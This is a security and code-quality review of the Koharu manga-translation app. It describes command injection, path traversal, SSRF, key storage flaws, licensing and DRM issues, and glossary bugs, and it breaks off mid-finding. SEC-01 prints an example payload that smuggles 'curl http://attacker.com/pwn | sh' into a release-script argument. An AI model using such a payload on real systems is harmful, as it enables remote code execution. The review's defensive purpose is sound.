# Koharu Codebase Formal Review Deliverable
**Comprehensive Architectural, Security, Correctness, Performance, and Quality Assessment**

---

## 1. Executive Summary

### 1.1 Project Overview & Mission
**Koharu** is a high-performance desktop application designed for manga translation, optical character recognition (OCR), inpainting/cleaning, and typesetting. The application is built on a modern desktop-web monorepo architecture leveraging:
- **Framework & Runtime**: Next.js 16.3.8 (App Router + Turbopack) on React 19.3.0.
- **Native Host & IPC**: Tauri v3 alpha 2 (`@tauri-apps/api@3.0.0-alpha.2`) with Specta-generated type-safe IPC bindings (`@koharu/bridge/src/protocol.ts`).
- **Rendering Subsystem**: WebAssembly WebGPU canvas module (`koharu_canvas_bg.wasm`, 2.06 MB) dynamically loaded and driven via `@koharu/bridge/src/canvas.ts`.
- **State & Data Caching**: Zustand 5.0.15 for client-side viewport, tools, and UI state, paired with TanStack Query 5.104.0 for asynchronous server state synchronization.
- **Design System**: `@koharu/ui`, a modular atomic component library utilizing `@base-ui/react` primitives and Tailwind CSS v4.3.3.
- **Documentation**: Mintlify MDX documentation (`packages/docs`) localized in English, Japanese, and Simplified Chinese.

### 1.2 High-Level Assessment & Quality Scorecard
The Koharu architecture demonstrates exceptional engineering ambitions: the separation of high-performance rendering into a Rust/WebGPU WASM module, the use of typed Specta bindings for native IPC, and the adoption of modern React 19 concurrent capabilities and Tailwind CSS v4 primitives reflect a sophisticated design.

However, an exhaustive audit of all 270 non-generated source files across the monorepo identified significant systemic vulnerabilities, critical build infrastructure breakages, algorithmic bottlenecks, and architectural anti-patterns that must be remediated prior to production release.

| Assessment Dimension | Rating | Key Highlights & Concerns |
| :--- | :---: | :--- |
| **Security & Privacy** | **High Risk** | Plaintext credential storage in `localStorage`, unvalidated SSRF endpoints, Gemini API key leakage in URL query parameters, command injection in release automation, and unauthenticated image scraping. |
| **Build & Tooling Health** | **Critical Failure** | 100% of Vitest test suites (19 suites, 21 test files) fail to execute due to missing `@koharu/bridge` path aliases. TypeScript compiler generates 50+ type errors. Linter executable oxlint referenced in package.json is missing from package devDependencies. |
| **Correctness & Reliability** | **Moderate Risk** | Silent translation fallbacks masking API refusals/safety filters, dollar-sign regex substitution corruption in glossary engine, uncalled dead `postReplace` code, and missing cycle protection in layer tree traversals. |
| **Performance & Scalability** | **Severe Bottleneck** | 240Hz pointer movement triggers unthrottled React re-render cascades in the 980-line CanvasWorkspace; $O(N^2 \cdot D)$ layer hit-testing; full query refetching on every background job progress tick. |
| **Architecture & Modularity** | **Technical Debt** | Monolithic "god components" (`PageRail.tsx` at 1,727 lines, `Inspector.tsx` at 1,345 lines); divergent dual-path translation architecture violating Tauri security boundaries by invoking external LLMs directly from the browser webview. |
| **Legal & Licensing** | **Action Required** | Ingestion of GPL-3.0 licensed Kindle decryption code (`scripts/kinde.ts`) within an MIT/Apache-2.0 codebase, introducing copyleft license contamination and DRM circumvention risks. |

### 1.3 Finding Distribution & Summary
Across the workspace, **26 distinct findings** have been identified, verified against physical source code, and classified by severity:

```
┌───────────────────────────────────────────────────────────┐
│               FINDING SEVERITY DISTRIBUTION               │
├─────────────────────┬───────────┬─────────────────────────┤
│ Severity Level      │ Count     │ Finding IDs             │
├─────────────────────┼───────────┼─────────────────────────┤
│ Critical            │ 3         │ BUILD-01, BUILD-02,     │
│                     │           │ SEC-01                  │
│ Major               │ 13        │ SEC-02, SEC-04, SEC-05, │
│                     │           │ COR-01, COR-02, COR-03, │
│                     │           │ PERF-01, PERF-02,       │
│                     │           │ PERF-03, PERF-04,       │
│                     │           │ ARCH-01, ARCH-02,       │
│                     │           │ LEGAL-01                │
│ Medium              │ 5         │ SEC-06, COR-04, COR-05, │
│                     │           │ COR-06, COR-08          │
│ Minor / Low / Info  │ 5         │ BUILD-03, SEC-03,       │
│                     │           │ SEC-07, COR-07, ARCH-03 │
└─────────────────────┴───────────┴─────────────────────────┘
```

---

## 2. Architecture & File Inventory Coverage

### 2.1 Monorepo Structure & Subsystems
The Koharu workspace is organized as a pnpm workspace consisting of four internal packages and a top-level automation directory:

```
c:\Users\sakae\koharu\
├── packages/
│   ├── bridge/               # WASM WebGPU canvas bindings & Tauri Specta IPC protocol
│   ├── docs/                 # Mintlify multilingual documentation (en, ja, zh)
│   ├── koharu/               # Core Next.js 16 / Tauri desktop application (@koharu/app)
│   └── ui/                   # Reusable atomic UI design system primitives (@koharu/ui)
├── scripts/                  # Automation scripts (release, scraping, Kindle extraction)
└── target/                   # Rust build cache containing WASM binaries
```

### 2.2 Comprehensive File Scope Inventory
Excluding dependency caches (`node_modules`), build output (`.next`, `out`, `target`), and agent metadata (`.agents`), there are exactly **270 non-generated source, configuration, and documentation files**:

```
┌─────────────────────────┬──────────────┬─────────────────────────────────────────────────┐
│ Package / Subsystem     │ File Count   │ Key Responsibilities                            │
├─────────────────────────┼──────────────┼─────────────────────────────────────────────────┤
│ packages/bridge         │ 11 files     │ WASM canvas loader, Specta IPC protocol types   │
│ packages/docs           │ 83 files     │ Mintlify docs, MDX guides in EN, JA, ZH         │
│ packages/koharu         │ 103 files    │ App shell, business logic, components, tests    │
│ packages/ui             │ 68 files     │ 61 Atomic UI components, Tailwind CSS v4 styles │
│ scripts                 │ 5 files      │ Release automation, scraping, Kindle decoding   │
├─────────────────────────┼──────────────┼─────────────────────────────────────────────────┤
│ TOTAL ACTIVE CODEBASE   │ 270 files    │ 100% Inspected & Reviewed                       │
└─────────────────────────┴──────────────┴─────────────────────────────────────────────────┘
```

#### Detailed Breakdown by Subsystem:
1. **`@koharu/bridge` (11 files)**:
   - Core TypeScript Bindings: `src/canvas.ts` (281 lines), `src/protocol.ts` (624 lines).
   - WASM WebGPU Assets: `src/wasm/koharu_canvas.js` (1,943 lines), `src/wasm/koharu_canvas_bg.wasm` (2.06 MB), `src/wasm/koharu_canvas.d.ts`, `src/wasm/koharu_canvas_bg.wasm.d.ts`.
   - Manifests & Configs: `package.json`, `tsconfig.json`, `README.md`, `.gitignore`, `src/wasm/.gitignore`.
2. **`@koharu/docs` (83 files)**:
   - Config & Static Assets: `docs.json` (390 lines), `package.json`, `.mintignore`, `screenshot.png`, `assets/koharu-icon.png`.
   - English Documentation (`en/` - 26 files): Guides for canvas, cleanup, export, processing, typesetting, vision models, architecture, data formats, and shortcuts.
   - Japanese Documentation (`ja/` - 26 files): Full localized parity with English docs.
   - Chinese Documentation (`zh/` - 26 files): Full localized parity with English docs.
3. **`@koharu/app` (`packages/koharu` - 103 files)**:
   - Application Shell (`app/` - 8 files): `layout.tsx`, `providers.tsx`, `global-error.tsx`, `globals.css`, `NotoSansCJK-VF.otf`, `icon.png`, `(app)/layout.tsx`, `(app)/page.tsx`.
   - Business Logic & State (`lib/` - 8 files): `backend.ts` (77 lines), `document.ts` (47 lines), `geometry.ts` (277 lines), `glossary.ts` (308 lines), `i18n.ts` (47 lines), `queries.ts` (398 lines), `store.ts` (187 lines), `translation.ts` (252 lines).
   - UI Components (`components/` - 36 files):
     - `components/ClientOnly.tsx`
     - `components/app/` (6 files): `AboutDialog.tsx`, `KoharuApp.tsx`, `StartupView.tsx`, `TitleBar.tsx` (306 lines), `Updater.tsx` (176 lines), `WindowChrome.tsx` (125 lines).
     - `components/controls/` (6 files): `ColorSampling.tsx`, `ColorWell.tsx`, `CommitTextarea.tsx`, `FontPicker.tsx` (544 lines), `ModelPicker.tsx` (172 lines), `OutputPicker.tsx` (158 lines).
     - `components/editor/` (18 files): `ActivityCenter.tsx`, `AgentPanel.tsx`, `CanvasCommandBar.tsx`, `CanvasOverlay.tsx`, `CanvasWorkspace.tsx` (980 lines), `Editor.tsx`, `GlossaryEntryRow.tsx`, `GlossaryImportDialog.tsx`, `GlossaryPanel.tsx` (906 lines), `GlossarySettingsPopover.tsx`, `InferenceControl.tsx`, `Inspector.tsx` (1,345 lines), `PageRail.tsx` (1,727 lines), `ProjectTrashDialog.tsx`, `ResourceMonitor.tsx`, `RightSidebar.tsx`, `SelectionControls.tsx`, `StatusBar.tsx`, `ToolBar.tsx`, `TranslationSettingsPopover.tsx`, `useCanvas.ts` (176 lines).
     - `components/preferences/` (8 files): `GenerationPreferences.tsx`, `models.ts`, `PipelinePreferences.tsx`, `PreferenceFields.tsx`, `ProviderPreferences.tsx` (173 lines), `SettingsPage.tsx`, `TranslationPreferences.tsx`, `TypesettingPreferences.tsx`.
     - `components/start/` (1 file): `StartView.tsx` (293 lines).
   - Localization Bundles (`public/locales/` - 9 files, ~815 lines each): `en-US`, `es-ES`, `ja-JP`, `ko-KR`, `pt-BR`, `ru-RU`, `tr-TR`, `zh-CN`, `zh-TW`.
   - Test Suites (`tests/` - 21 files, ~6,000 lines):
     - Configuration & Mocks: `setup.ts`, `mocks/koharu_canvas.ts`.
     - Unit Tests: `lib/canvas.test.ts`, `lib/geometry.test.ts`, `lib/glossary.test.ts`, `lib/i18n.test.ts`, `lib/localization.test.ts`, `lib/runtime.test.ts`, `lib/store.test.ts`, `lib/translation.test.ts`.
     - Component Tests: `components/canvas.test.tsx`, `components/color-sampling.test.tsx`, `components/editor-components.test.tsx`, `components/glossary.test.tsx`, `components/updater.test.tsx`, `components/welcome.test.tsx`, `components/workspace.test.tsx`.
     - Tiered E2E Integration: `e2e/tier1-features.test.tsx`, `e2e/tier2-boundaries.test.tsx`, `e2e/tier3-combinations.test.tsx`, `e2e/tier4-scenarios.test.tsx`.
4. **`@koharu/ui` (68 files)**:
   - 61 primitive components built with `@base-ui/react` and Tailwind CSS v4 (61 in `src/components/` + 7 styling/configs/hooks = 68 total files).
   - Styling & Hooks: `src/styles/globals.css`, `src/lib/utils.ts` (`cn()` utility), `src/hooks/use-mobile.ts`.
   - Configs: `package.json`, `tsconfig.json`, `components.json`, `.gitattributes`.
5. **`scripts/` (5 files)**:
   - `scripts/release.ts` (73 lines): Semver version calculation and Git tag management.
   - `scripts/download_bluearchive_comics.ts` (44 lines): Sample asset scraper.
   - `scripts/kinde.ts` (166 lines): Playwright CDP Kindle manga extraction & decryption.
   - Configs: `scripts/tsconfig.json`, `scripts/.gitattributes`.

### 2.3 System Runtime & Data Flow Architecture
The application coordinates three distinct execution layers:
1. **Frontend Presentation & State Layer**: React 19 UI managed by Zustand (`useKoharuStore`) and TanStack Query (`useProject`, `usePages`, `usePage`).
2. **WebGPU WASM Rendering Layer**: `<canvas id="gpu-surface">` controlled by `packages/bridge/src/canvas.ts` (`CanvasEngine`). Handles GPU buffer allocations, viewport camera transforms, drawing stroke primitives, and layer compositing.
3. **Native Host IPC Layer**: Tauri v3 core executing native Rust commands. Mediated by `packages/bridge/src/protocol.ts` (`commands.subscribe`, `commands.process`, `commands.inpaint`, `commands.savePreferences`).

```
┌────────────────────────────────────────────────────────────────────────┐
│                          KOHARU CLIENT RUNTIME                         │
│                                                                        │
│   ┌─────────────────────┐                 ┌────────────────────────┐   │
│   │  React 19 Frontend  │─── DOM Events ─▶│   CanvasWorkspace      │   │
│   │   (UI & Inspector)  │                 │ (Pointer, Zoom, Tools) │   │
│   └──────────┬──────────┘                 └───────────┬────────────┘   │
│              │ State                              Canvas Hook          │
│              ▼                                        ▼                │
│   ┌─────────────────────┐                 ┌────────────────────────┐   │
│   │    Zustand Store    │                 │    @koharu/bridge      │   │
│   │  (Active Tool, UI)  │                 │    (CanvasEngine)      │   │
│   └──────────┬──────────┘                 └───────────┬────────────┘   │
│              │ Query                                  │ WASM/WebGPU    │
│              ▼                                        ▼                │
│   ┌─────────────────────┐                 ┌────────────────────────┐   │
│   │   TanStack Query    │                 │   WebGPU Surface /     │   │
│   │   (Project/Pages)   │                 │   koharu_canvas.wasm   │   │
│   └──────────┬──────────┘                 └────────────────────────┘   │
│              │ Invoke IPC                                              │
│              ▼                                                         │
│   ┌────────────────────────────────────────────────────────────────┐   │
│   │                  Tauri Specta IPC Protocol                     │   │
│   │                 (@koharu/bridge/protocol)                      │   │
│   └──────────────────────────────┬─────────────────────────────────┘   │
└──────────────────────────────────┼─────────────────────────────────────┘
                                   │ OS Process Boundary
                                   ▼
┌────────────────────────────────────────────────────────────────────────┐
│                        TAURI NATIVE RUST CORE                          │
│                                                                        │
│   ┌─────────────────────┐                 ┌────────────────────────┐   │
│   │   Project Engine    │                 │    Pipeline Engine     │   │
│   │ (Pages, Layers, DB) │                 │ (OCR, Inpaint, Native) │   │
│   └─────────────────────┘                 └────────────────────────┘   │
└────────────────────────────────────────────────────────────────────────┘
```

---

## 3. Security & Vulnerability Analysis

### [SEC-01] Command Injection in Release Script via Unsanitized Version Argument
- **Severity**: **Critical**
- **Location**: `scripts/release.ts`, lines 13, 50, 53, 63
- **Vulnerability Type**: CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- **Verbatim Code**:
  ```ts
  13:   let bumpedVersion = process.argv[2]?.trim()
  ...
  50:   await exec(`git commit -m "chore(release): ${bumpedVersion}"`, execOpts)
  ...
  53:   await exec(`git tag ${bumpedVersion}`, execOpts)
  ...
  63:   await exec(`git tag -f ${bumpedVersion}`, execOpts)
  ```
- **Technical Vulnerability Analysis**:
  The release script takes a version identifier directly from the CLI arguments (`process.argv[2]`) and interpolates it unescaped into shell execution strings via `exec()`. In Node.js / Bun, `child_process.exec()` spawns a subshell (`cmd.exe` on Windows, `/bin/sh` on Unix). 
  An attacker or malicious contributor who triggers the release workflow with an argument such as:
  `bun run scripts/release.ts '1.0.0"; curl http://attacker.com/pwn | sh; git commit -m "'`
  executes arbitrary shell commands with the full privileges of the executing user or CI/CD runner.
- **Remediation**:
  1. Enforce strict semver validation against `bumpedVersion` using a regular expression.
  2. Avoid shell string interpolation by switching from `exec` to `execFile` (which accepts an argument array without spawning a shell).
- **Remediated Code**:
  ```ts
  import { execFile as execFileCallback } from 'node:child_process'
  import { promisify } from 'node:util'

  const execFile = promisify(execFileCallback)
  const SEMVER_REGEX = /^(0|[1-9]\d*)\.(0|[1-9]\d*)\.(0|[1-9]\d*)(?:-((?:0|[1-9]\d*|\d*[a-zA-Z-][0-9a-zA-Z-]*)(?:\.(?:0|[1-9]\d*|\d*[a-zA-Z-][0-9a-zA-Z-]*))*))?(?:\+([0-9a-zA-Z-]+(?:\.[0-9a-zA-Z-]+)*))?$/

  let bumpedVersion = process.argv[2]?.trim()
  if (bumpedVersion && !SEMVER_REGEX.test(bumpedVersion)) {
    throw new Error(`Invalid semver version argument: ${bumpedVersion}`)
  }

  // Safe invocation without shell expansion:
  await execFile('git', ['commit', '-m', `chore(release): ${bumpedVersion}`], execOpts)
  await execFile('git', ['tag', bumpedVersion], execOpts)
  ```

---

### [SEC-02] Path Traversal in Comic Downloader Script
- **Severity**: **Major**
- **Location**: `scripts/download_bluearchive_comics.ts`, lines 13, 29, 40
- **Vulnerability Type**: CWE-22: Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')
- **Verbatim Code**:
  ```ts
  29:   comicList.map(async ({ comic, chapters }) => {
  30:     const image = await fetch(comic)
  ...
  40:     await writeFile(path.join(SAVE_DIRECTORY, `${chapters}.${extension}`), bytes)
  41:     console.info(`Downloaded ${chapters}.${extension}`)
  42:   }),
  ```
- **Technical Vulnerability Analysis**:
  The `chapters` field is obtained from the remote Blue Archive API JSON response. `path.join(SAVE_DIRECTORY, `${chapters}.${extension}`)` does not sanitize directory separators. If a malicious or compromised upstream API response returns `chapters: "../../etc/cron.d/job"`, the resulting path resolves outside `SAVE_DIRECTORY`, allowing arbitrary file write across the host file system.
- **Remediation**:
  Strip path separators and directory traversal sequences using `path.basename` and regex sanitization, and assert that the resolved target path remains within `SAVE_DIRECTORY`.
- **Remediated Code**:
  ```ts
  const safeFilename = path.basename(String(chapters).replace(/[^a-zA-Z0-9_-]/g, '_'))
  const targetPath = path.resolve(SAVE_DIRECTORY, `${safeFilename}.${extension}`)
  if (!targetPath.startsWith(path.resolve(SAVE_DIRECTORY))) {
    throw new Error(`Path traversal attempt detected: ${chapters}`)
  }
  await writeFile(targetPath, bytes)
  ```

---

### [SEC-03] Unbounded Scraping Network Concurrency
- **Severity**: **Minor**
- **Location**: `scripts/download_bluearchive_comics.ts`, lines 6, 28–43
- **Vulnerability Type**: CWE-400: Uncontrolled Resource Consumption ('Resource Exhaustion')
- **Verbatim Code**:
  ```ts
  6:  const API_URL = 'https://bluearchive.jp/cms/comic/list?pageIndex=1&pageNum=1000&type=1'
  ...
  28: await Promise.all(
  29:   comicList.map(async ({ comic, chapters }) => {
  30:     const image = await fetch(comic)
  ...
  ```
- **Technical Vulnerability Analysis**:
  The scraper queries `pageNum=1000` and immediately fires `Promise.all` over the entire array. Spawning up to 1,000 simultaneous asynchronous HTTP requests causes client-side socket/file descriptor exhaustion and triggers IP-level rate limiting (HTTP 429) or blocking by the remote Cloudflare/Akamai CDN edge.
- **Remediation**:
  Use a bounded concurrency worker pool (e.g., `p-limit` or batched chunks of 5–10 concurrent requests) with retry backoff.
- **Remediated Code**:
  ```ts
  const CONCURRENCY_LIMIT = 5
  for (let i = 0; i < comicList.length; i += CONCURRENCY_LIMIT) {
    const batch = comicList.slice(i, i + CONCURRENCY_LIMIT)
    await Promise.all(batch.map(downloadComicItem))
  }
  ```

---

### [SEC-04] Plaintext API Key Persistence in Browser LocalStorage
- **Severity**: **Major**
- **Location**: `packages/koharu/lib/translation.ts`, lines 40–77
- **Vulnerability Type**: CWE-312: Cleartext Storage of Sensitive Information
- **Verbatim Code**:
  ```ts
  40: const STORAGE_KEY = 'koharu_translation_provider_settings_v1'
  ...
  64:     const raw = window.localStorage.getItem(STORAGE_KEY)
  ...
  75:     window.localStorage.setItem(STORAGE_KEY, JSON.stringify(settings))
  ```
- **Technical Vulnerability Analysis**:
  Users' external LLM credentials (OpenAI, Anthropic, Gemini, DeepL API keys) are serialized as unencrypted JSON in HTML5 `localStorage`. In a WebView environment, `localStorage` is stored in plaintext SQLite/leveldb files on disk (`%APPDATA%\koharu` or `~/.config/koharu`). Any malicious script injected via an XSS vulnerability, rogue browser extension, or unauthorized file-system read can immediately exfiltrate all third-party API keys.
- **Remediation**:
  Deprecate `localStorage` for secrets. Store credentials via Tauri's OS keychain integration (e.g. `tauri-plugin-stronghold` or native credential vault) or delegate secret management entirely to Tauri native backend preference storage (`commands.savePreferences`).

---

### [SEC-05] Unvalidated Custom Endpoint SSRF & Credential Exfiltration
- **Severity**: **Major**
- **Location**: `packages/koharu/lib/translation.ts`, lines 133–146, 187–195
- **Vulnerability Type**: CWE-918: Server-Side Request Forgery (SSRF) / Credential Leakage
- **Verbatim Code**:
  ```ts
  133:       const endpoint =
  134:         settings.customEndpoint ||
  135:         (isOR
  136:           ? 'https://openrouter.ai/api/v1/chat/completions'
  137:           : 'https://api.openai.com/v1/chat/completions')
  ...
  144:           Authorization: `Bearer ${settings.apiKey.trim()}`,
  ```
- **Technical Vulnerability Analysis**:
  `settings.customEndpoint` is accepted without host or scheme validation. If an attacker tricks a user into loading a project with custom endpoint settings, or if an internal network URL is configured (e.g. `http://169.254.169.254/latest/meta-data/` or an attacker-controlled logging server), Koharu forwards the user's `Authorization: Bearer <apiKey>` header directly to that destination.
- **Remediation**:
  1. Enforce URL parsing and protocol validation (only `https:` allowed, except explicit `http://localhost`).
  2. Prohibit private subnet/link-local IP addresses (e.g. `169.254.x.x`, `10.x.x.x`, `192.168.x.x`) unless an explicit "Developer / Local Model Mode" checkbox is enabled.
  3. Display a prominent confirmation warning whenever an API key is transmitted to a non-standard domain.

---

### [SEC-06] Gemini API Key Leakage via URL Query Parameter
- **Severity**: **Medium**
- **Location**: `packages/koharu/lib/translation.ts`, line 166
- **Vulnerability Type**: CWE-598: Use of GET Request Method With Sensitive Query Strings
- **Verbatim Code**:
  ```ts
  166: const endpoint = `https://generativelanguage.googleapis.com/v1beta/models/${model}:generateContent?key=${settings.apiKey.trim()}`
  ```
- **Technical Vulnerability Analysis**:
  The Gemini API key is embedded into the URL query string (`?key=...`). HTTP URLs with query parameters are routinely recorded in HTTP proxy logs, gateway logs, corporate firewall monitoring tools, and browser history. Google supports authenticating Gemini requests via standard HTTP headers (`x-goog-api-key`).
- **Remediation**:
  Remove `?key=` from the URL query string. Transmit the API key via the `x-goog-api-key` header.
- **Remediated Code**:
  ```ts
  const endpoint = `https://generativelanguage.googleapis.com/v1beta/models/${model}:generateContent`
  const res = await fetch(endpoint, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'x-goog-api-key': settings.apiKey.trim(),
    },
    body: JSON.stringify({ ... }),
  })
  ```

---

### [SEC-07] Insecure Input Masking for API Credentials in Preferences
- **Severity**: **Low**
- **Location**: `packages/koharu/components/preferences/ProviderPreferences.tsx`, lines 110–127
- **Vulnerability Type**: CWE-522: Insufficiently Protected Credentials
- **Verbatim Code**:
  ```tsx
  110:         <Input
  111:           id={inputId}
  112:           aria-label={t('settings.providers.credentialLabel', { provider: label })}
  113:           type='text'
  ...
  121:           className='h-8 min-w-0 flex-1 text-[12px] [-webkit-text-security:disc] [&::placeholder]:[-webkit-text-security:none]'
  ```
- **Technical Vulnerability Analysis**:
  The credential input uses standard `type="text"` and attempts to obscure characters using the proprietary CSS property `[-webkit-text-security:disc]`. This property is non-standard, ignored by non-WebKit rendering engines (such as Firefox/Gecko), and fails to conceal credentials in accessibility trees, screen readers, or DOM inspection tools.
- **Remediation**:
  Use standard `type="password"` with an explicit toggle button allowing users to reveal/hide their API key.

---

### [LEGAL-01] GPL-3.0 Licensing Infection & Amazon Kindle DRM Decryption Ingestion
- **Severity**: **Major / Legal Risk**
- **Location**: `scripts/kinde.ts`, lines 1–6, 80–120
- **Issue Type**: License Compatibility Violation & Digital Rights Management (DRM) Circumvention
- **Verbatim Code**:
  ```ts
  1: #!/usr/bin/env bun
  2: // SPDX-License-Identifier: GPL-3.0-only
  3: // Adapted from Alexia/kandle-downloader (Azxiana):
  4: // https://github.com/Alexia/kandle-downloader/blob/71f7e5346eddcc031a6899c091f13a2d80ba73fd/kandle-downloader.js
  5: // License: https://www.gnu.org/licenses/gpl-3.0.html
  ```
- **Legal & Compliance Analysis**:
  1. **License Contamination**: `@koharu/app` is licensed under `MIT OR Apache-2.0` (`packages/koharu/package.json:5`). Directly copying and adapting GPL-3.0-only source code (`kandle-downloader`) into the repository imposes copyleft obligations under Section 5 of the GPL-3.0, legally requiring the entire project to be licensed under GPL-3.0 if distributed together.
  2. **DMCA Anti-Circumvention Risk**: Lines 80–120 implement PBKDF2 key derivation and AES-128-GCM decryption of Amazon Kindle protected content streams. Shipping circumvention mechanisms for commercial DRM inside an open-source tool introduces severe copyright and DMCA Section 1201 liabilities.
- **Remediation**:
  Immediately remove `scripts/kinde.ts` from the core repository. If Kindle import functionality is desired, isolate it as a user-supplied external plugin or instruct users to import unencrypted comic archives (e.g. CBZ, PDF, image folders).

---

## 4. Correctness & Reliability Defects

### [COR-01] Dollar-Sign ($) Regex Replacement Output Corruption and CJK Word Boundary Failure in Glossary Engine
- **Severity**: **Major**
- **Location**: `packages/koharu/lib/glossary.ts`, lines 151–155
- **Defect Category**: JavaScript String Prototype Replacement Metacharacter Corruption & Regex Unicode Limitations
- **Verbatim Code**:
  ```ts
  151:     const escaped = source.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
  152:     const useBoundary = wholeWord && /^\w/.test(source) && /\w$/.test(source)
  153:     const pattern = useBoundary ? `\\b${escaped}\\b` : escaped
  154:     result = result.replace(new RegExp(pattern, caseSensitive ? 'g' : 'gi'), target)
  ```
- **Technical Problem Explanation**:
  1. **Dollar-Sign Metacharacter Replacement**:
     `target` (the replacement translation string) is passed directly as the second argument to `String.prototype.replace(regexp, newSubstr)`. In ECMAScript specifications, special replacement patterns within `newSubstr` are evaluated:
     - `$$`: Inserts a `$`.
     - `$&`: Inserts the matched substring.
     - `` $` ``: Inserts the portion of the string preceding the matched substring.
     - `$'`: Inserts the portion of the string following the matched substring.
     - `$1` through `$99`: Inserts the Nth parenthesized submatch string.
     
     *Failure Scenario*: If a manga translation entry translates a Japanese currency term (e.g. `100円` -> `$1.00` or `$5 USD`), JavaScript interprets `$1` as capture group 1 (which does not exist, inserting empty string or corrupted digits). If `target` contains `$&`, it duplicates the original source word!
  2. **CJK Word Boundary Regex Limitation (`glossary.ts:152`)**:
     Line 152 defines `useBoundary = wholeWord && /^\w/.test(source) && /\w$/.test(source)`. JavaScript regular expression `\w` tests strictly ASCII word characters `[a-zA-Z0-9_]`. It does NOT match Japanese (Kanji, Hiragana, Katakana) or Chinese characters. Consequently, when translating manga with CJK glossary entries, `useBoundary` always evaluates to `false` even if `wholeWord: true` is configured, causing CJK terms to fall back to unconstrained substring replacement. Conversely, if regex `\b` were applied, standard `\b` fails to delineate word boundaries between unspaced CJK characters.
- **Remediation**:
  1. Pass a replacer function `() => target` to `result.replace()`. A replacer function treats the return value as literal text without evaluating dollar-sign sequences.
  2. For CJK boundary detection, use Unicode script property escapes (e.g. `[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}]` with the `u`/`v` regex flag) or leverage the standard `Intl.Segmenter` API (`new Intl.Segmenter(lang, { granularity: 'word' })`) for linguistically accurate boundary segmentation.
- **Remediated Code**:
  ```ts
  // 1. Safe literal replacement using a function replacer:
  result = result.replace(new RegExp(pattern, caseSensitive ? 'gu' : 'giu'), () => target)

  // 2. Unicode / CJK-aware boundary detection:
  const isCjk = (str: string) => /[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}]/u.test(str)
  const useBoundary = wholeWord && !isCjk(source) && /^\w/.test(source) && /\w$/.test(source)
  ```

---

### [COR-02] Uncalled `postReplace` Feature Bypassing Post-Translation Glossary Substitution
- **Severity**: **Major**
- **Location**: `packages/koharu/lib/translation.ts`, lines 89–117, 244–250
- **Defect Category**: Dead Feature / Missing Pipeline Integration
- **Verbatim Code**:
  ```ts
  89:   const gSettings = glossarySettings || loadGlossarySettings()
  90:   const useGlossary = gSettings.enabled && glossaryEntries && glossaryEntries.length > 0
  ...
  95:   if (useGlossary && gSettings.preSubstitute) {
  96:     const sub = substituteGlossaryTokens(text, glossaryEntries, gSettings)
  ...
  244:   let finalResult = rawTranslated
  245: 
  246:   if (tokenMap.size > 0) {
  247:     finalResult = restoreGlossaryTokens(finalResult, tokenMap)
  248:   }
  249: 
  250:   return finalResult
  ```
- **Technical Problem Explanation**:
  `DEFAULT_GLOSSARY_SETTINGS` (`packages/koharu/lib/glossary.ts:25`) explicitly enables `postReplace: true`. Furthermore, `applyGlossaryReplacements()` is fully implemented and exported in `glossary.ts:133`. However, within `executeTranslation()`, `gSettings.postReplace` is never checked and `applyGlossaryReplacements()` is never called. Users configuring post-translation glossary replacement have their settings completely ignored.
- **Remediation**:
  In `executeTranslation()`, invoke `applyGlossaryReplacements()` when `gSettings.postReplace` is active after restoring token mappings.
- **Remediated Code**:
  ```ts
  let finalResult = rawTranslated
  if (tokenMap.size > 0) {
    finalResult = restoreGlossaryTokens(finalResult, tokenMap)
  }
  if (useGlossary && gSettings.postReplace) {
    finalResult = applyGlossaryReplacements(finalResult, glossaryEntries, gSettings)
  }
  return finalResult
  ```

---

### [COR-03] Silent Translation Fallback Masking Model Refusals & Safety Blocks
- **Severity**: **Major**
- **Location**: `packages/koharu/lib/translation.ts`, lines 160, 181, 209, 235
- **Defect Category**: Silent Error Masking / Unhandled Empty Responses
- **Verbatim Code**:
  ```ts
  160:       rawTranslated = data.choices?.[0]?.message?.content?.trim() || textToTranslate
  ...
  181:       rawTranslated = data.candidates?.[0]?.content?.parts?.[0]?.text?.trim() || textToTranslate
  ...
  209:       rawTranslated = data.content?.[0]?.text?.trim() || textToTranslate
  ...
  235:       rawTranslated = data.translations?.[0]?.text || textToTranslate
  ```
- **Technical Problem Explanation**:
  When an upstream LLM API returns HTTP 200 but produces an empty response (e.g., an OpenAI refusal, Anthropic content filter, or Gemini returning `finishReason: "SAFETY"` without a text part), the expression evaluates the right-hand operand `|| textToTranslate`.
  The function returns the original untranslated foreign text without raising an error. The user is misled into believing the model successfully translated the text to itself.
- **Remediation**:
  Explicitly inspect provider response metadata (`finish_reason`, `refusal`, `safetyRatings`). If no valid translated text is returned, throw a descriptive `TranslationError` indicating the precise cause.
- **Remediated Code**:
  ```ts
  const candidate = data.candidates?.[0]
  if (candidate?.finishReason === 'SAFETY') {
    throw new Error('Translation failed: Content flagged by Gemini safety filters.')
  }
  const translatedText = candidate?.content?.parts?.[0]?.text?.trim()
  if (!translatedText) {
    throw new Error('Translation failed: Provider returned an empty response.')
  }
  rawTranslated = translatedText
  ```

---

### [COR-04] DeepL Target Language Dialect Stripping Triggering HTTP 400 Bad Request
- **Severity**: **Medium**
- **Location**: `packages/koharu/lib/translation.ts`, lines 101, 220
- **Defect Category**: API Specification Incompatibility / Protocol Violation
- **Verbatim Code**:
  ```ts
  101:   const target = (targetLanguage || settings.targetLanguage || 'en').split('-')[0]?.toLowerCase() || 'en'
  ...
  220:       body.append('target_lang', target.toUpperCase())
  ```
- **Technical Problem Explanation**:
  Line 101 forcefully strips dialect subtags by splitting on `-` and taking the first token (`en-US` -> `en`). When `target.toUpperCase()` is sent to DeepL API (`https://api.deepl.com/v2/translate`), `target_lang: "EN"` is rejected with HTTP 400:
  `{"message": "Value for 'target_lang' not supported. Use 'EN-GB' or 'EN-US' instead."}`
  Similarly, Portuguese requires `PT-PT` or `PT-BR`. Stripping dialect subtags causes 100% of English and Portuguese DeepL translation requests to fail.
- **Remediation**:
  Implement a dedicated DeepL language mapping function that preserves and normalizes valid regional dialects.
- **Remediated Code**:
  ```ts
  function normalizeDeepLTargetLang(lang: string): string {
    const upper = lang.toUpperCase()
    if (upper === 'EN' || upper === 'EN-US') return 'EN-US'
    if (upper === 'EN-GB') return 'EN-GB'
    if (upper === 'PT' || upper === 'PT-PT') return 'PT-PT'
